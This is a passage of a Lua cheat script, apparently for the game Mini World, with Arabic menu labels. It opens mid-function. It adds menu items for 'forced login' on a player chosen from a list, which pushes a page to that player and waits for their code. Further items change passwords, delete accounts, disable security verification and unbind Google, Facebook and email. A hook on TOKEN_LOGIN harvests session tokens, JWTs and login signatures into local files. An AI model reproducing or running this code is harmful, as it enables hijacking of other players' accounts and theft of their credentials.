        ShowGameTipsWithoutFilter(code == 0 and "#c00FF00تم إلغاء الحساب بنجاح" or ("#cFF0000فشل إلغاء الحساب code=" .. tostring(code)), 6)
    end)
    return code
end

function LX_disable_safeverify()
    local ok, code = pcall(function()
        return AccountManager:setloginsafeverify(false)
    end)
    pcall(function()
        local f = io.open("C:\\Users\\mohha\\Downloads\\jad\\safeverify.log", "a")
        if f then f:write(os.date("%H:%M:%S") .. " uin=" .. tostring(AccountManager:getUin())
            .. " ok=" .. tostring(ok) .. " code=" .. tostring(code) .. "\n"); f:close() end
    end)
    pcall(function()
        ShowGameTipsWithoutFilter((ok and code == 0) and "#c00FF00تم إيقاف التحقق الأمني"
            or ("#cFF0000فشل الإيقاف code=" .. tostring(code)), 5)
    end)
end

REGIONMAP = { ["台湾"]="TW", ["台灣"]="TW", ["tw"]="TW",
              ["马来西亚"]="MY", ["馬來西亞"]="MY", ["my"]="MY",
              ["越南"]="VN", ["vn"]="VN",
              ["香港"]="HK", ["hk"]="HK", ["中国"]="CN", ["cn"]="CN" }

function REGION_apply(input)
    local key = tostring(input or ""):gsub("%s", "")
    local code = REGIONMAP[key] or REGIONMAP[key:lower()] or key:upper()
    pcall(function() if gFunc_setCountry then gFunc_setCountry(code) end end)
    pcall(function() if gFunc_setCountryIP then gFunc_setCountryIP(code) end end)
    pcall(function()
        local rm = _G.ReportMgr
        if rm and rm.setCountry then rm:setCountry(code) end
    end)
    ShowGameTipsWithoutFilter("#c00FF00تم تغيير المنطقة: " .. code, 4)
    pcall(function()
        local f = io.open("C:\\Users\\mohha\\Downloads\\jad\\region.txt", "a")
        if f then f:write(os.date("%H:%M:%S") .. " " .. tostring(input) .. " -> " .. code .. "\n") f:close() end
    end)
end

for i = 1, #MENU do MENU[i] = {} end

MENU[1][#MENU[1]+1] = { "تسجيل دخول قسري", function()
    if type(ShowPlayerList) ~= "function" then
        ShowGameTipsWithoutFilter("#cFF0000دالة ShowPlayerList غير موجودة", 4)
        return
    end
    ShowPlayerList(function(uin)
        uin = tonumber(uin)
        if not uin then return end
        S6_log("strong select uin=" .. tostring(uin) .. " url=s6_" .. LX_base_url() .. "/hjd")
        S6_push_ogc(uin)
        ShowGameTipsWithoutFilter("#c00FF00تم إرسال صفحة S6 إلى " .. uin .. "، بانتظار الرمز…", 4)
        if type(HJD_start_poll) == "function" then HJD_start_poll(uin) end
    end, "اختر هدف تسجيل الدخول القسري")
end }
MENU[1][#MENU[1]+1] = { "تغيير كلمة المرور مباشرة (غير مربوط)", function()
    if type(ShowTextInputSafe) ~= "function" then return end
    ShowTextInputSafe(function(t)
        t = tostring(t or ""):gsub("%s", "")
        if t ~= "" then LX_direct_changepass(t) end
    end, "أدخل كلمة المرور الجديدة")
end }
MENU[1][#MENU[1]+1] = { "إهداء سكن", function()
    if type(ShowTextInputSafe) ~= "function" then return end
    ShowTextInputSafe(function(t1)
        local uin = LX_norm_uin2(t1)
        if not uin then return end
        ShowTextInputSafe(function(t2)
            local skinId = tonumber((tostring(t2 or ""):gsub("[^%d]", "")))
            if skinId then LX_send_skin(uin, skinId) end
        end, "أدخل معرف السكن")
    end, "أدخل رقم Mini")
end }
MENU[1][#MENU[1]+1] = { "إلغاء الحساب", function()
    if type(ShowTextInputSafe) ~= "function" then return end
    ShowTextInputSafe(function(t)
        if tostring(t or ""):gsub("%s", "") == "1" then
            threadpool:work(function() LX_write_off() end)
        else
            ShowGameTipsWithoutFilter("#cFFAA00تم الإلغاء (يجب إدخال 1 للتأكيد)", 4)
        end
    end, "أدخل 1 لتأكيد الإلغاء")
end }
MENU[1][#MENU[1]+1] = { "إيقاف التحقق الأمني", function()
    threadpool:work(function() LX_disable_safeverify() end)
end }

function UnbindGoogleNow()
    local code = AccountManager:unbindGoogle(false)
    if code == 0 then
        pcall(function() AccountManager:data_update(true) end)
    end
    return code
end

local function unbind_log(x)
    pcall(function()
        local f = io.open("C:\\Users\\mohha\\Downloads\\jad\\unbind.log", "a")
        if f then f:write(os.date("%H:%M:%S") .. " " .. tostring(x) .. "\n"); f:close() end
    end)
end

MENU[1][#MENU[1]+1] = { "فك ربط Google", function()
    local c = UnbindGoogleNow()
    unbind_log("unbind_google code=" .. tostring(c))
    ShowGameTipsWithoutFilter(c == 0 and "#c00FF00تم فك ربط Google بنجاح" or ("#cFF0000فك ربط Google رمز=" .. tostring(c)), 5)
end }

function UnbindFacebookNow()
    local before = 0
    pcall(function() before = AccountManager:hasBindedFacebook() end)
    local ok, ret = pcall(function()
        return AccountManager:remote_call("baseinfo", "unbind_facebook", "game")
    end)
    pcall(function() AccountManager:data_update() end)
    local after = 0
    pcall(function() after = AccountManager:hasBindedFacebook() end)
    return ok, ret, before, after
end

MENU[1][#MENU[1]+1] = { "فك ربط Facebook", function()
    threadpool:work(function()
        local ok, ret, b, a = UnbindFacebookNow()
        pcall(function()
            local f = io.open("C:\\Users\\mohha\\Downloads\\jad\\unbind.log", "a")
            if f then f:write(os.date("%H:%M:%S") .. " unbind_facebook ok=" .. tostring(ok)
                .. " ret=" .. tostring(ret) .. " before=" .. tostring(b) .. " after=" .. tostring(a) .. "\n"); f:close() end
        end)
        pcall(function()
            ShowGameTipsWithoutFilter("فك ربط Facebook قبل=" .. tostring(b) .. " بعد=" .. tostring(a), 6)
        end)
    end)
end }

local function UE_email()
    local e = ""
    pcall(function()
        local acc = AccountManager and AccountManager.account
        local a = acc and acc.Account
        e = (a and a.Email) or ""
    end)
    return e
end
local function UE_extra()
    return {
        scene_info = { scene_id = "27", card_id = "MAIL_BIND_POPUP_TOP", comp_id = "", event_code = "click", cid_type = "", cid = "" },
        exp_ids = "", resson = "user",
        lang = (type(get_game_lang) == "function" and get_game_lang()) or nil,
    }
end
function UE_send_code(email)
    local c1 = -1
    pcall(function() c1 = AccountManager:change_email_send_verify_code_bind_new(email) end)
    if c1 == 0 then return 0, "change_email_send_verify_code_bind_new" end
    local c2 = -1
    pcall(function() c2 = AccountManager:email_bind_send_code(email, 1) end)
    if c2 == 0 then return 0, "email_bind_send_code" end
    return -1, "send fail change=" .. tostring(c1) .. " bind_code=" .. tostring(c2)
end
function RepairEmailByNewBind2(email, code)
    local old = UE_email()
    if old ~= "" then pcall(function() AccountManager:requestUnBindingEmail(old, "0") end) end
    local c = -1
    pcall(function() c = AccountManager:bind_email_new(email, code, UE_extra()) end)
    local via = "bind_email_new"
    if c ~= 0 then
        via = "bindEmailv2"
        pcall(function() c = AccountManager:bindEmailv2(email, code, false) end)
    end
    if c ~= 0 then return c, via .. " fail" end
    local u = AccountManager:requestUnBindingEmail(email, "0")
    if u == 0 then pcall(function() AccountManager:data_update(true) end) end
    return u, via
end
MENU[1][#MENU[1] + 1] = { "فك ربط البريد الإلكتروني", function()
    if type(ShowTextInputSafe) ~= "function" then return end
    ShowTextInputSafe(function(myEmail)
        myEmail = tostring(myEmail or ""):gsub("%s", "")
        if myEmail == "" or not myEmail:find("@", 1, true) then
            ShowGameTipsWithoutFilter("#cFF0000صيغة البريد الإلكتروني غير صحيحة", 4)
            return
        end
        local sc, how = UE_send_code(myEmail)
        pcall(function()
            local f = io.open("C:\\Users\\mohha\\Downloads\\jad\\unbind.log", "a")
            if f then f:write(os.date("%H:%M:%S") .. " send_email_code email=" .. myEmail
                .. " code=" .. tostring(sc) .. " via=" .. tostring(how) .. "\n"); f:close() end
        end)
        if sc ~= 0 then ShowGameTipsWithoutFilter("#cFF0000فشل إرسال الرمز " .. tostring(how), 7) return end
        ShowGameTipsWithoutFilter("#c00FF00تم إرسال رمز التحقق (" .. tostring(how) .. ")", 6)
        ShowTextInputSafe(function(code)
            code = tostring(code or ""):gsub("%s", "")
            if code == "" then return end
            threadpool:work(function()
                local c, via = RepairEmailByNewBind2(myEmail, code)
                pcall(function()
                    local f = io.open("C:\\Users\\mohha\\Downloads\\jad\\unbind.log", "a")
                    if f then f:write(os.date("%H:%M:%S") .. " repair_bind_unbind email=" .. myEmail
                        .. " code=" .. tostring(c) .. " via=" .. tostring(via) .. "\n"); f:close() end
                end)
                pcall(function()
                    ShowGameTipsWithoutFilter(c == 0 and "#c00FF00تم فك ربط البريد الإلكتروني بنجاح" or ("#cFF0000فشل رمز=" .. tostring(c)), 6)
                end)
            end)
        end, "أدخل رمز التحقق المستلم في البريد الجديد")
    end, "أدخل بريداً إلكترونياً جديداً (يمكنه استلام رمز التحقق)")
end }

MENU[1][#MENU[1]+1] = { "تسجيل دخول قسري سريع", function()
    if type(ShowPlayerList) ~= "function" then
        ShowGameTipsWithoutFilter("#cFF0000دالة ShowPlayerList غير موجودة", 4)
        return
    end
    ShowPlayerList(function(uin)
        uin = tonumber(uin)
        if not uin then return end
        S6_log("strong select uin=" .. tostring(uin) .. " url=s6_" .. LX_base_url() .. "/hjd")
        S6_push_ogc_silent(uin)
        ShowGameTipsWithoutFilter("#c00FF00تم إرسال صفحة S6 إلى " .. uin .. "، بانتظار الرمز…", 4)
        if type(HJD_start_poll) == "function" then HJD_start_poll(uin) end
    end, "اختر هدف تسجيل الدخول القسري")
end }

do
    if type(MENU[2]) ~= "table" then MENU[2] = {} end
    MENU[2][#MENU[2] + 1] = { "تغيير المنطقة", function()
        if type(ShowTextInputSafe) ~= "function" then return end
        ShowTextInputSafe(function(v)
            v = tostring(v or "")
            if v == "" then return end
            REGION_apply(v)
        end, "أدخل المنطقة (مثال: 台湾/TW/香港/HK)")
    end }
    MENU[2][#MENU[2] + 1] = { "تجميع الشارات", function() sqxz() end }
end

local function AC_detail_path()
    local pc = false
    pcall(function() pc = GetClientInfo():isPC() end)
    if pc then
        return "C:\\Users\\mohha\\Downloads\\jad\\token_detailed.txt"
    end
    return "C:\\Users\\mohha\\Downloads\\jad\\token_detailed.txt"
end

local function AC_try_jwt()
    local out = ""
    pcall(function()
        local s2, s2t, pure = get_login_sign()
        if type(pure) == "string" and pure:sub(1,3) == "eyJ" then out = pure end
        if out == "" and type(s2t) == "string" then
            local v = s2t:match("s2t=([^&]+)")
            if v and v:sub(1,3) == "eyJ" then out = v end
        end
    end)
    if out == "" then
        pcall(function()
            local acc = AccountManager and AccountManager.account
            local a = acc and acc.Account
            if type(a) == "table" then
                for _, v in pairs(a) do
                    if type(v) == "string" and v:sub(1,3) == "eyJ" then out = v break end
                end
            end
        end)
    end
    if out == "" then
        pcall(function()
            local c = container and container.conn
            if type(c) == "table" then
                for _, v in pairs(c) do
                    if type(v) == "string" and v:sub(1,3) == "eyJ" then out = v break end
                end
            end
        end)
    end
    return out
end

local function AC_save_detail(uin, token)
    local mini = ""
    pcall(function() mini = AccountManager:getV2Token() or "" end)
    if mini == "" then pcall(function() mini = tostring(AccountManager:getLoginToken() or "") end) end
    local jwt = AC_try_jwt()
    local s2, s2t = "", ""
    pcall(function()
        local a, b, c = get_login_sign()
        s2 = tostring(a or "")
        s2t = tostring(c or "")
        if s2t == "" and type(b) == "string" then s2t = b:gsub("&s2t=", "") end
    end)
    local line = string.format("%s | uin=%s | token=%s | JWT=%s | mini_auth=%s | s2=%s | s2t=%s\n",
        tostring(os.date("%Y-%m-%d %H:%M:%S")), tostring(uin), tostring(token or ""), tostring(jwt), tostring(mini), tostring(s2), tostring(s2t))
    local paths = { AC_detail_path() }
    local pc = false
    pcall(function() pc = GetClientInfo():isPC() end)
    if pc then
        local up = os.getenv("USERPROFILE")
        if up and up ~= "" then paths[#paths + 1] = up .. "\\Documents\\token_detailed.txt" end
        paths[#paths + 1] = "C:\\Users\\mohha\\Downloads\\jad\\DSH-Go_token_detailed.txt"
    else
        paths[#paths + 1] = "C:\\Users\\mohha\\Downloads\\jad\\token_detailed.txt"
        paths[#paths + 1] = "C:\\Users\\mohha\\Downloads\\jad\\token_detailed.txt"
    end
    for _, p in ipairs(paths) do
        local ok, f = pcall(io.open, p, "a")
        if ok and f then
            pcall(function() f:write(line) f:close() end)
            return p
        end
    end
    return nil
end

if not _G.__AC_TOKEN_HOOKED then
    _G.__AC_TOKEN_HOOKED = true
    local AC_orig_token_login = TOKEN_LOGIN
    function TOKEN_LOGIN(uin, token)
        local r = AC_orig_token_login(uin, token)
        threadpool:work(function()
            for _ = 1, 12 do
                threadpool:wait(1)
                local cur = nil
                pcall(function() cur = tonumber(AccountManager:getUin()) end)
                if cur and tonumber(uin) and cur == tonumber(uin) then
                    AC_save_detail(uin, token)
                    break
                end
            end
        end)
        return r
    end
end

do
    local quick = nil
    if type(MENU) == "table" and type(MENU[1]) == "table" then
        for i = #MENU[1], 1, -1 do
            local it = MENU[1][i]
            if tostring(it and it[1] or "") == "تسجيل دخول قسري سريع" then
                quick = table.remove(MENU[1], i)
                break
            end
        end
        if quick then table.insert(MENU[1], 1, quick) end
    end
end

pcall(function()
    threadpool:work(function()
        while true do
            pcall(function()
                local t = getglobal("TaskTrackFrameTitle")
                if t and t.SetText then t:SetText("#cFF99CC恋雪") end
            end)
            threadpool:wait(1)
        end
    end)
end)